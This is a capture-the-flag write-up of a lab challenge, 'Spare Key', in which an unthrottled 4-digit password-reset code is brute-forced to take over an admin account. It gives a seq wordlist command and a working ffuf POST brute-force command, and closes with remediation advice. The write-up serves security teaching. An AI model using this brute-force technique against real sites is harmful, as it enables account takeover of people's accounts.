# CTF Writeup: Spare Key
**Platform:** WebverseLabs Pro  
**Difficulty:** Junior  
**Category:** Broken Authentication / Rate Limiting  
**Flag:** `WEBVERSE{268032106e1d85d2dabab1efec29f573}`

---

## Briefing Summary

Heartwood Outfitters is a small business site built by a co-founder with no web security background. The password reset flow uses a short 4-digit numeric code (chosen because hex tokens "confused customers"). The verify endpoint has no rate limit, no CAPTCHA, and no account lockout — making the 10,000-code space fully enumerable.

---

## Reconnaissance

Browsing the site revealed:

- Admin email address: `admin@heartwood-outfitters.example`
- Password reset endpoint: `/account/reset`

The reset form had three fields on a single page:
- `email`
- `code`
- `password`

Submitting an incorrect code returned the error: `Invalid email or code.`

---

## Vulnerability Analysis

The password reset flow had two critical weaknesses:

**1. Short numeric code space**  
A 4-digit numeric code has only 10,000 possible values (0000–9999). This is trivially enumerable.

**2. No rate limiting or lockout**  
The `/account/reset` endpoint accepted unlimited requests with no throttling, CAPTCHA, or account lockout after failed attempts. This meant all 10,000 codes could be tested in seconds.

Together, these two weaknesses made the reset flow completely bypassable.

---

## Exploitation

### Step 1: Generate the wordlist

```bash
seq -w 0 9999 > codes.txt
```

This generates all 4-digit codes from `0000` to `9999` with zero-padding, giving exactly 10,000 entries.

### Step 2: Brute-force the reset code with ffuf

```bash
ffuf -X POST \
  -u https://TARGET/account/reset \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -d "email=admin%40heartwood-outfitters.example&code=FUZZ&password=newpass123" \
  -w codes.txt \
  -fr "Invalid email or code."
```

**Key flags:**
- `-X POST` — send as POST request
- `-d` — URL-encoded POST body with `FUZZ` in the code field
- `-fr` — filter out responses containing the failure message
- Any response **not** filtered is a successful reset

### Step 3: Result

ffuf found a valid code at approximately request 3097:

```
3097    [Status: 302, Size: 727, Duration: 402ms]
```

A 302 redirect indicates the server accepted the code and reset the password.

### Step 4: Login

Logged in with:
- **Email:** `admin@heartwood-outfitters.example`
- **Password:** `newpass123`

Retrieved the flag from the admin dashboard.

---

## Impact

An unauthenticated attacker can take over any account by:
1. Triggering a password reset for the target email
2. Brute-forcing the 4-digit code in seconds
3. Setting a new password and logging in

This is a **full account takeover** with no prior access required.

---

## Remediation

1. **Use cryptographically random tokens** — replace 4-digit codes with at least 128-bit hex tokens (32+ hex characters), making brute-force computationally infeasible.
2. **Enforce rate limiting** — limit reset attempts per IP and per email (e.g., 5 attempts before lockout).
3. **Add account lockout** — invalidate the reset code after N failed attempts.
4. **Set code expiry** — codes should expire after a short window (e.g., 10–15 minutes).
5. **One-time use** — invalidate the code immediately after successful use.

---

*Writeup by Amit | WebverseLabs Pro CTF Series*
